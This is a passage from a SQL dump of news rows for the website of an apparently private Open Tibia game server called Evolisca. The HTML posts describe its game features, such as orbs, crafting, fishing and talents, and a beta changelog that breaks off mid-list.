style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Monster Orbs spawn when killing a monster. Only the player who defeated the monster can take the orb. The orb can increase damage, experience, and loot for a limited time. It can also give you an aura for a limited time, which will help you to kill the monster.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"UxHCi9g.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FUxHCi9g.jpg&amp;hash=f3fa0ea0ec246d1bd64153c3ff2df3a8\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FUxHCi9g.jpg&amp;hash=f3fa0ea0ec246d1bd64153c3ff2df3a8\" alt=\"UxHCi9g.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/UxHCi9g.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Monster Skull:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">We have four different kinds of skulls: white, green, red, and black. They appear after killing a monster. Every skull adds to the monster\'s damage, health, experience, and loot.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"55s9Srd.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F55s9Srd.jpg&amp;hash=e6a01ee92429b5e62b9a0758f609a923\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F55s9Srd.jpg&amp;hash=e6a01ee92429b5e62b9a0758f609a923\" alt=\"55s9Srd.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/55s9Srd.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Daily Reward:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Go to the daily reward quest every day, fight the monster and boss, and claim your reward. Mounts, outfits, wings, auras, shaders, birds, money, star coins, and talent coins are among the rewards. Everything is dependent on your luck.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"cRr0bYw.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FcRr0bYw.jpg&amp;hash=b2aa8fd29d69013082268744cef9fbeb\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FcRr0bYw.jpg&amp;hash=b2aa8fd29d69013082268744cef9fbeb\" alt=\"cRr0bYw.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/cRr0bYw.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<span style=\"color: #ffffff;\">&nbsp;</span>\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"5bILhOe.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F5bILhOe.png&amp;hash=bdee0970b63313e244dbbb5652aaf8cc\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F5bILhOe.png&amp;hash=bdee0970b63313e244dbbb5652aaf8cc\" alt=\"5bILhOe.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/5bILhOe.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Enhanced Item System:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Engaging in upgrades allows you to bolster the stats of your items, elevating their effectiveness in combat. Through the upgrading process, various attributes of your items, including armor, defense, attack power, attack bonuses, critical hit damage, damage increase, damage reduction, dodge chance, damage penetration, life leech, and mana leech, can be significantly improved.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">The upgrade system presents a maximum level cap of 10, enabling you to enhance your items to their fullest potential. However, the level of upgrades achieved is subject to the capricious nature of luck.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"6dxgN1t.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F6dxgN1t.jpg&amp;hash=9619ca78810fd58164113fcbe367bace\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F6dxgN1t.jpg&amp;hash=9619ca78810fd58164113fcbe367bace\" alt=\"6dxgN1t.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/6dxgN1t.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">The Talents feature:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">is the most essential feature of Evolisca, and it allows you to improve your character\'s abilities. Outfits, mounts, auras, shaders, birds, wings, and footprints can all be used to gain talent points. Quests can also be used to acquire talent points; each quest awards one talent point. You can also get talent points from NPCs in the spawning. If you complete the NPC\'s tasks, he will reward you with talent points and other items. To remove talents, you must first obtain a talent token, which can be obtained from dungeons and all monsters.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"ED1xCrK.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FED1xCrK.jpg&amp;hash=396fcdf959c354148388a1f0b0aadd57\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FED1xCrK.jpg&amp;hash=396fcdf959c354148388a1f0b0aadd57\" alt=\"ED1xCrK.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/ED1xCrK.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Market:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">The market system in Evolisca facilitates the effortless buying and selling of items. You have complete control throughout your offer and can post items for sale with ease using either money or premium points. All you have to do to list an item is right-click on it, pick \'Add Market,\' and enter the desired currency (gold or premium points) as well as the length of the offer.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"hEkyyF8.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FhEkyyF8.jpg&amp;hash=e4cd2e11112c044df9ac5599bc24870d\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FhEkyyF8.jpg&amp;hash=e4cd2e11112c044df9ac5599bc24870d\" alt=\"hEkyyF8.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/hEkyyF8.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"0tat6Qk.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F0tat6Qk.png&amp;hash=e62b12ed44e521d260327ba179448afc\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F0tat6Qk.png&amp;hash=e62b12ed44e521d260327ba179448afc\" alt=\"0tat6Qk.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/0tat6Qk.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Bosses and Cooldowns:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Prepare for thrilling battles against formidable bosses that emerge at regular intervals within Evolisca. These powerful adversaries spawn every hour at different locations, offering you the chance to test your mettle and claim valuable rewards.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">To stay informed about the status of these bosses, whether they are currently alive or have been defeated, you can rely on the Cooldown Module integrated into the game. This handy tool provides real-time updates, ensuring you are aware of the availability of boss encounters and can plan your strategies accordingly.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"D29e7lc.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FD29e7lc.jpg&amp;hash=81ba91e41b51f6c193e8fffdf6d332c7\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FD29e7lc.jpg&amp;hash=81ba91e41b51f6c193e8fffdf6d332c7\" alt=\"D29e7lc.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/D29e7lc.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<span style=\"color: #ffffff;\">&nbsp;</span>\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"1arVRxK.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F1arVRxK.png&amp;hash=048db265fc000c7fbd9fb644a0aef57b\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F1arVRxK.png&amp;hash=048db265fc000c7fbd9fb644a0aef57b\" alt=\"1arVRxK.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/1arVRxK.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Waypoints:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Within the expansive realm of Evolisca, you will discover a network of convenient waypoints designed to facilitate your travels. Initially, three waypoints, namely Temple, Tasker, and Quests Room, are readily available for your use, providing essential destinations for your adventures.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">To unlock additional waypoints, you embark on a personal journey. By standing on the designated waypoint tile in various spawn locations, you can activate and unlock new waypoints, expanding your navigation options across the realm. Additionally, you can utilize the checkpoint located on the second floor of the Temple or access the world map through the shop, both of which serve as alternative means to swiftly traverse the land.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"QxBMVvc.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FQxBMVvc.jpg&amp;hash=dcfa911c18e3f123139ba83dd8561c30\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FQxBMVvc.jpg&amp;hash=dcfa911c18e3f123139ba83dd8561c30\" alt=\"QxBMVvc.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/QxBMVvc.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<span style=\"color: #ffffff;\">&nbsp;</span>\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"YPqpqOH.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FYPqpqOH.png&amp;hash=cd3340b5874ecf640bf8de0c156058b2\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FYPqpqOH.png&amp;hash=cd3340b5874ecf640bf8de0c156058b2\" alt=\"YPqpqOH.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/YPqpqOH.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Reward Chest:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Upon vanquishing formidable bosses, your hard-earned rewards await you in the designated reward chest. This system ensures that the spoils of victory are safely stored and readily accessible for collection. It is important to note that the reward chest operates exclusively for regular bosses and raid bosses, maximizing the efficiency of the reward distribution process.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"oYE2Nze.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FoYE2Nze.jpg&amp;hash=91e8b8b94e57b4ecce419274e0c105ed\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FoYE2Nze.jpg&amp;hash=91e8b8b94e57b4ecce419274e0c105ed\" alt=\"oYE2Nze.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/oYE2Nze.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<span style=\"color: #ffffff;\">&nbsp;</span>\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"0iFnTxv.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F0iFnTxv.png&amp;hash=ce7dc253e6b864652bb105f94bb1c76e\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F0iFnTxv.png&amp;hash=ce7dc253e6b864652bb105f94bb1c76e\" alt=\"0iFnTxv.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/0iFnTxv.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Craft system:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">To start using the craft machine, you need to complete the quest first. The crafting system has four categories:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Utility: In this category, you can craft stones to increase your skill and regeneration, and items like unlimited SSA and unlimited Might Ring. Ingredient: In this category, you can craft ingredients needed for crafting other items.</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Enchants: This category allows you to craft end-game sets.Cosmetics: In this category, you can craft mounts, outfits, and items needed for quests. Each craft has its social skills and required ingredients.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"jDE0Ng0.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FjDE0Ng0.png&amp;hash=5fb0069cb9fdb72eba5f1f3eba9f9ee0\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FjDE0Ng0.png&amp;hash=5fb0069cb9fdb72eba5f1f3eba9f9ee0\" alt=\"jDE0Ng0.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/jDE0Ng0.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"VrJsFBa.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FVrJsFBa.jpg&amp;hash=6dc1aac7abd0c6db54e789a1c8c4c2d6\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FVrJsFBa.jpg&amp;hash=6dc1aac7abd0c6db54e789a1c8c4c2d6\" alt=\"VrJsFBa.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/VrJsFBa.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"zVx9VI1.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FzVx9VI1.png&amp;hash=8359e5ade5e977d8ffc0baa5dca20169\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FzVx9VI1.png&amp;hash=8359e5ade5e977d8ffc0baa5dca20169\" alt=\"zVx9VI1.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/zVx9VI1.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"YZknoZW.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FYZknoZW.jpg&amp;hash=51ed97807809b54e3dab1c0db84d8002\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FYZknoZW.jpg&amp;hash=51ed97807809b54e3dab1c0db84d8002\" alt=\"YZknoZW.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/YZknoZW.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Fish System:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">In Evolisca, there are five types of fish, each requiring social skills to be hunted from the sea.</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">You can buy fishing rods from Alissa, and each rod has a chance to break and requires a specific skill level to use.</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Fishing Rod: Skills required - 10.</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Great Rod: Skills required - 50.</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Master Rod: Skills required - 70.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Fish: restore some health and provide a longer-lasting food effect compared to normal food.</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Different types of fish offer various bonuses: Green Perch: Restores some mana and provides a longer-lasting food effect than normal food and fish. Northern Pike: Grants +5 distance skill, +5 melee skill, +5 magic levels, and regeneration of 500 hp/mana per second for 1 hour.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Rainbow Trout: Grants +10 distance skill, +10 melee skill, +10 magic levels, and regeneration of 1000 hp/mana per second for 1 hour.Wanda Fish: Provides a 10% attack speed increase, 10% damage reduction, 10% damage increase, and regeneration of 1000 hp/mana per second for 1 hour.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"QFo9R5Z.jpg\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FQFo9R5Z.jpg&amp;hash=6e3bb32d3b2cb063aaf00da71d41bc31\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2FQFo9R5Z.jpg&amp;hash=6e3bb32d3b2cb063aaf00da71d41bc31\" alt=\"QFo9R5Z.jpg\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/QFo9R5Z.jpg\" data-zoom-target=\"1\" /></span></div>\r\n<span style=\"color: #ffffff;\">&nbsp;</span>\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"0MhrRvx.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F0MhrRvx.png&amp;hash=0319f3ecd8fc191991f75888f3ae6923\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F0MhrRvx.png&amp;hash=0319f3ecd8fc191991f75888f3ae6923\" alt=\"0MhrRvx.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/0MhrRvx.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">Online Points:</span><br style=\"box-sizing: border-box;\" /><span style=\"color: #ffffff;\">Every 30 minutes you spend online in Evolisca, you will receive +1 online points. These points can be used with Khlfawy NPC on the 2nd floor of the temple.</span><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" />\r\n<div class=\"bbImageWrapper  js-lbImage\" style=\"box-sizing: border-box; display: inline-block; max-width: 100%;\" title=\"89h6BRx.png\" data-src=\"/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F89h6BRx.png&amp;hash=fe48a14bc12944bd89f707317d593337\" data-lb-sidebar-href=\"\" data-lb-caption-extra-html=\"\" data-single-image=\"1\"><span style=\"color: #ffffff;\"><img class=\"bbImage\" style=\"box-sizing: border-box; border-style: none; max-width: 100%; height: auto;\" title=\"\" src=\"https://otland.net/proxy.php?image=https%3A%2F%2Fi.imgur.com%2F89h6BRx.png&amp;hash=fe48a14bc12944bd89f707317d593337\" alt=\"89h6BRx.png\" width=\"\" height=\"\" data-url=\"https://i.imgur.com/89h6BRx.png\" data-zoom-target=\"1\" /></span></div>\r\n<br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><br style=\"box-sizing: border-box;\" /><span style=\"box-sizing: border-box; font-weight: bold; color: #ffffff;\">And countless other experiences are waiting to be discovered in Evolisca. Don\'t miss out on the excitement and join now to immerse yourself in this captivating world.&nbsp;</span></div>', 1, 1702644804, 1, 6470, 6470, 1702644919, '0', '', 'images/news/announcement.jpg', 0),
(52, 'Charms System In Evolisca', '<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/vrK7IfM.png\" alt=\"\" width=\"700\" height=\"628\" /></p>', 1, 1702653279, 1, 6497, 6497, 1702659271, '0', '', 'images/news/announcement.jpg', 0),
(53, 'Tips About Evolisca!', '<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/LxQeqVN.png\" alt=\"\" width=\"697\" height=\"398\" /><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/31BZ5Lq.png\" alt=\"\" width=\"696\" height=\"556\" /></p>', 1, 1702910638, 3, 6497, 6497, 1702910657, '0', '', 'images/news/announcement.jpg', 0);
INSERT INTO `myaac_news` (`id`, `title`, `body`, `type`, `date`, `category`, `player_id`, `last_modified_by`, `last_modified_date`, `comments`, `article_text`, `article_image`, `hidden`) VALUES
(56, 'Beta Phase 1 Completed!', '<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/nOXyKip.jpg\" alt=\"\" width=\"473\" height=\"266\" /></p>\r\n<p style=\"text-align: center;\">Hello,&nbsp;</p>\r\n<p style=\"text-align: center;\">We are happy to announce that Beta Phase 1 Has been completed, our main target in Phase 1 was stability &amp; balance, more content will be added in Phase 2 to be tested and maintained, any suggestions OR QoL Enhancement Requested maybe already on our to-do list, you can check it out on our discord channel.</p>\r\n<p style=\"text-align: center;\">&nbsp;</p>\r\n<pre dir=\"ltr\">Beta Changelog&nbsp;</pre>\r\n<h2 dir=\"ltr\" style=\"text-align: center;\"><span style=\"color: #339966;\">Added</span></h2>\r\n<ul style=\"list-style-type: circle; text-align: center;\">\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Help Channel now has 30 second slow-mode</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Info message about dungeons and daily boss / how to leave&nbsp;</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- All tasks now grants Star Coin &amp; Task Points upon completion</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- Stamina refiller to Task Boss loot table</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- New Island, includes bosses, missions and quests</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"1\">\r\n<p dir=\"ltr\" role=\"presentation\">- 2 Raids&nbsp;</p>\r\n</li>\r\n<ul>\r\n<li dir=\"ltr\" aria-level=\"2\">\r\n<p dir=\"ltr\" role=\"presentation\">- Goblins, can be killed by strange mallet west from Malak When the monster get killed, it drops a bag, and by clicking on it you\'re getting the reward in your backpack</p>\r\n</li>\r\n<li dir=\"ltr\" aria-level=\"2\">\r\n<p dir=\"ltr\" role=\"presentation\">- 